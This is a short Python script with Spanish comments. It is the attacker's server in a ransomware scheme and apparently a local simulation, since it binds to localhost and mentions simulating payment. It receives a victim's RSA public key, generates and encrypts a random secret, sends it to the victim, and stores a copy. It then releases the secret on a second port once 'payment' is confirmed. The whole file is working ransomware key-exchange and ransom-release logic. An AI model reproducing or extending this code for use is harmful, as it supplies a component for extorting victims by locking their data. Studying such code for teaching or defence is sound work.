import socket
import pickle
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP
import os

HOST = '127.0.0.1'
PORT = 5000

def start_server():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((HOST, PORT))
    server.listen(1)

    print("[+] Atacante esperando conexión...")

    conn, addr = server.accept()
    print(f"[+] Conectado con víctima: {addr}")

    # Recibir clave pública de la víctima
    pkv_data = conn.recv(4096)
    pkv = RSA.import_key(pkv_data)

    print("[+] Clave pública recibida")

    # Generar secreto s
    s = os.urandom(16)
    print("[+] Secreto generado")

    # Cifrar s con RSA
    cipher_rsa = PKCS1_OAEP.new(pkv)
    c = cipher_rsa.encrypt(s)

    # Enviar c a la víctima
    conn.sendall(c)
    print("[+] Secreto cifrado enviado")

    # Guardar secreto para recuperación
    with open("secret.bin", "wb") as f:
        f.write(s)

    print("[+] Secreto guardado para recuperación")

    conn.close()
    server.close()

def send_secret():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((HOST, PORT+1))
    server.listen(1)

    print("[+] Esperando solicitud de recuperación...")

    conn, addr = server.accept()

    with open("secret.bin", "rb") as f:
        s = f.read()

    conn.sendall(s)
    print("[+] Secreto enviado para recuperación")

    conn.close()
    server.close()

if __name__ == "__main__":
    start_server()

    input("Presiona ENTER para simular pago y recuperación...\n")

    send_secret()